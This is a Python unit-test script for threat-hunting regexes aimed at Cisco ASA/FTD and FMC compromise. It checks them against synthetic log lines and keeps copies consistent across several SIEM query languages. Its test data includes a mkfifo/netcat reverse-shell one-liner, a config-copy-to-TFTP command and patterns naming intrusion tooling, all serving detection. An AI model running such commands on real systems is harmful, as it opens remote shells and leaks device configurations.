#!/usr/bin/env python3
"""
test_patterns.py - unit tests for the regexes shared across every platform in this repo.

Why this exists
---------------
The same handful of regexes (risky admin commands, FMC intrusion tooling, user/IP
extraction, source-IP extraction, the fault message-ID list) is copied into KQL, SPL,
CrowdStrike CQL, SentinelOne PowerQuery and the triage script. A typo in one copy silently
turns a detection into a no-op. This script:

  1. Tests each canonical pattern against small synthetic log lines, positive and
     look-alike negative. The lines follow the message formats in Cisco's ASA syslog guide
     and the commands Talos published. None of them is exploit content.
  2. Checks that every platform file carries the SAME pattern, in that platform's string
     encoding (KQL verbatim @"...", SPL "...", CQL /.../i with escaped slashes, PowerQuery
     '...' with doubled backslashes).
  3. Checks that every place listing the fault message IDs lists all twelve.

Run:   python3 scripts/test_patterns.py        Exit 0 = all passed.
"""
import re
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
Q = ROOT / "queries"

# ---------------------------------------------------------------------------------------
# Canonical patterns (Python / PCRE / RE2 compatible)
# ---------------------------------------------------------------------------------------
P_ADMIN = (r"(?i)(no logging|logging message \d+ level|logging (trap|buffered|host) |checkheaps|coredump|"
           r"username \S+ (password|privilege)|enable password|aaa (authentication|authorization)|"
           r"\bcapture \S+|copy \S+ (tftp|ftp|scp|http|https|smb):|boot system|config-register|"
           r"(http|ssh|telnet) \S+ \S+ (outside|internet|untrust))")
P_FMC = (r"(?i)(package_info\.pl\s+\S*license\.tmp|license\.tmp\s+--lsm|"
         r"mkfifo /tmp/\w+;\s*cat /tmp/\w+\s*\|\s*/bin/sh|OmniQuery\.pl\s+-db\s+mdb|"
         r"java\s+-jar\s+\S*cmd\.jar|socks5\.py|F6C1F0E7)")
P_USERIP = r"User\s*<?([^>\s]+?)>?\s+IP\s*<?([0-9a-fA-F.:]+)>?"
P_SRC = r"(?:with client|for) \S+?:([0-9a-fA-F.:]+)/"
ERROR_IDS = ["199010", "199011", "716505", "716507", "716508", "716509", "716510",
             "716515", "716516", "716519", "716522", "716528"]

passed = failed = 0


def ok(name, cond):
    global passed, failed
    if cond:
        passed += 1
    else:
        failed += 1
        print("FAIL", name)


# ---------------------------------------------------------------------------------------
# 1. Behaviour
# ---------------------------------------------------------------------------------------
admin = re.compile(P_ADMIN)
admin_hits = [
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'no logging message 302013'",
    "%ASA-5-111008: User 'enable_15' executed the 'logging message 302014 level 7' command.",
    "%ASA-5-111008: User 'enable_15' executed the 'logging trap errors' command.",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'checkheaps check-interval 0'",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'no coredump enable'",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'username svc password ***** privilege 15'",
    "%ASA-5-111008: User 'enable_15' executed the 'enable password *****' command.",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'aaa authentication ssh console LOCAL'",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'capture cap1 interface inside'",
    "%ASA-5-111008: User 'enable_15' executed the 'copy running-config tftp://198.51.100.9/cfg' command.",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'http 0.0.0.0 0.0.0.0 outside'",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'ssh 0.0.0.0 0.0.0.0 outside'",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'boot system disk0:/asa.SPA'",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'config-register 0x41'",
]
admin_misses = [
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'access-list OUT extended permit tcp any any eq 443'",
    "%ASA-5-111008: User 'enable_15' executed the 'logging enable' command.",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'http server enable'",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'ssh timeout 5'",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'http 10.20.0.0 255.255.255.0 inside'",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'username alice attributes'",
    "%ASA-5-111008: User 'enable_15' executed the 'copy /noconfirm disk0:/a.cfg disk0:/b.cfg' command.",
    "%ASA-5-111010: User 'admin', running 'CLI' from IP 10.20.0.5, executed 'route outside 0.0.0.0 0.0.0.0 203.0.113.1'",
]
for s in admin_hits:
    ok(f"ADMIN should match: {s[-60:]}", admin.search(s))
for s in admin_misses:
    ok(f"ADMIN should not match: {s[-60:]}", not admin.search(s))

fmc = re.compile(P_FMC)
fmc_hits = [
    "/usr/local/sf/bin/package_info.pl /var/tmp/license.tmp --lsm",
    "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 198.51.100.1 3090 >/tmp/f",
    "/var/jre/bin/java -jar cmd.jar '/var/sf/bin/OmniQuery.pl -db mdb -e SELECT'",
    "python3 /var/tmp/socks5.py -p 1080",
    "GET /csm/home.jsp?F6C1F0E7=Y2xhc3M= HTTP/1.1",
]
fmc_misses = [
    "/usr/local/sf/bin/package_info.pl --version",
    "mkfifo /tmp/pipe",
    "java -jar /opt/app/service.jar",
    "/var/sf/bin/OmniQuery.pl -db eventdb -e SELECT",
    "cat /var/tmp/license.txt",
]
for s in fmc_hits:
    ok(f"FMC should match: {s[:60]}", fmc.search(s))
for s in fmc_misses:
    ok(f"FMC should not match: {s[:60]}", not fmc.search(s))

ui = re.compile(P_USERIP)
m = ui.search("%ASA-6-716038: Group <CORP> User <alice> IP <192.0.2.10> Authentication: successful, Session Type: WebVPN.")
ok("USERIP angle brackets", m and m.groups() == ("alice", "192.0.2.10"))
m = ui.search("%ASA-6-716001: Group CORP User bob IP 198.51.100.66 WebVPN session started.")
ok("USERIP plain", m and m.groups() == ("bob", "198.51.100.66"))
m = ui.search("%ASA-6-113039: Group <CORP> User <carol.smith@example.com> IP <2001:db8::5> AnyConnect parent session started.")
ok("USERIP email + IPv6", m and m.groups() == ("carol.smith@example.com", "2001:db8::5"))
ok("USERIP no match on 113004", not ui.search("%ASA-6-113004: AAA user authentication Successful : server = 10.1.1.1 : user = alice"))

src = re.compile(P_SRC)
m = src.search("%ASA-6-725001: Starting SSL handshake with client outside:198.51.100.7/50000 to 203.0.113.10/443 for TLS session")
ok("SRC 725001", m and m.group(1) == "198.51.100.7")
m = src.search("%ASA-6-302013: Built inbound TCP connection 9 for outside:198.51.100.8/50001 (198.51.100.8/50001) to identity:203.0.113.10/443 (203.0.113.10/443)")
ok("SRC 302013", m and m.group(1) == "198.51.100.8")
ok("SRC no match on 199005", not src.search("%ASA-6-199005: Startup begin"))

# ---------------------------------------------------------------------------------------
# 2. Same pattern in every platform file, in that platform's encoding
# ---------------------------------------------------------------------------------------
def noi(p):
    return p[4:] if p.startswith("(?i)") else p


encodings = {
    "kql":  lambda p: '@"' + p + '"',
    "spl":  lambda p: '"' + p + '"',
    "cql":  lambda p: "/" + noi(p).replace("/", r"\/") + "/i",
    "pq":   lambda p: "'" + p.replace("\\", "\\\\") + "'",
}
where = {
    "ADMIN": {"kql": ["kql/00_top1_vpn_headend_integrity.kql", "kql/05_admin_and_config_changes.kql"],
              "spl": ["spl/00_top1_vpn_headend_integrity.spl", "spl/05_admin_and_config_changes.spl"],
              "cql": ["crowdstrike/asaftd_hunts.cql"], "pq": ["sentinelone/asaftd_hunts.pq"]},
    "FMC":   {"kql": ["kql/09_fmc_branch.kql"], "spl": ["spl/09_fmc_branch.spl"],
              "cql": ["crowdstrike/asaftd_hunts.cql"], "pq": ["sentinelone/asaftd_hunts.pq"]},
    "USERIP": {"kql": ["kql/00_classify_asaftd_activity.kql", "kql/03_auth_bypass_and_session_handoff.kql",
                       "kql/04_auth_spray_and_mfa_disruption.kql"]},
    "SRC":   {"kql": ["kql/00_classify_asaftd_activity.kql", "kql/01_vpn_portal_scan_and_bursts.kql",
                      "kql/02_unplanned_reload_and_crash.kql"]},
}
pats = {"ADMIN": P_ADMIN, "FMC": P_FMC, "USERIP": P_USERIP, "SRC": P_SRC}
for name, plats in where.items():
    for plat, files in plats.items():
        needle = encodings[plat](pats[name])
        for f in files:
            ok(f"{name} copy in {f}", needle in (Q / f).read_text(encoding="utf-8"))

# SPL and CQL carry USERIP / SRC with named groups; strip the names and compare.
def strip_names(t):
    return re.sub(r"\?<\w+>", "", t)

for f in ["spl/03_auth_bypass_and_session_handoff.spl", "spl/00_classify_asaftd_activity.spl"]:
    ok(f"USERIP (named) in {f}", P_USERIP in strip_names((Q / f).read_text(encoding="utf-8")))
ok("USERIP (named) in CQL", P_USERIP in strip_names((Q / "crowdstrike/asaftd_hunts.cql").read_text(encoding="utf-8")))
for f in ["spl/00_classify_asaftd_activity.spl", "spl/01_vpn_portal_scan_and_bursts.spl", "spl/02_unplanned_reload_and_crash.spl"]:
    ok(f"SRC (named) in {f}", P_SRC in strip_names((Q / f).read_text(encoding="utf-8")))

# The triage script uses the same admin regex.
tri = (ROOT / "scripts" / "asaftd_triage.py").read_text(encoding="utf-8")
import importlib.util
spec = importlib.util.spec_from_file_location("triage", ROOT / "scripts" / "asaftd_triage.py")
T = importlib.util.module_from_spec(spec)
spec.loader.exec_module(T)
ok("triage ADMIN_RE identical", T.ADMIN_RE.pattern == noi(P_ADMIN) and T.ADMIN_RE.flags & re.I)
ok("triage ERROR_IDS identical", T.ERROR_IDS == set(ERROR_IDS))

# ---------------------------------------------------------------------------------------
# 3. Every list of fault IDs has all twelve
# ---------------------------------------------------------------------------------------
for f in ["kql/00_top1_vpn_headend_integrity.kql", "kql/02_unplanned_reload_and_crash.kql",
          "spl/00_top1_vpn_headend_integrity.spl", "spl/02_unplanned_reload_and_crash.spl",
          "sentinelone/asaftd_hunts.pq"]:
    t = (Q / f).read_text(encoding="utf-8")
    ok(f"all fault IDs in {f}", all(i in t for i in ERROR_IDS))
cql_err = re.compile(r"^(199010|199011|7165(05|07|08|09|10|15|16|19|22|28))$")
ok("CQL fault regex covers the twelve and nothing near them",
   all(cql_err.match(i) for i in ERROR_IDS) and not any(cql_err.match(x) for x in ("716500", "716513", "199002", "716527")))
sig = (ROOT / "rules" / "sigma" / "net_cisco_asa_internal_fault.yml").read_text(encoding="utf-8")
ok("all fault IDs in Sigma", all(i in sig for i in ERROR_IDS))

print(f"{passed} passed, {failed} failed")
sys.exit(1 if failed else 0)
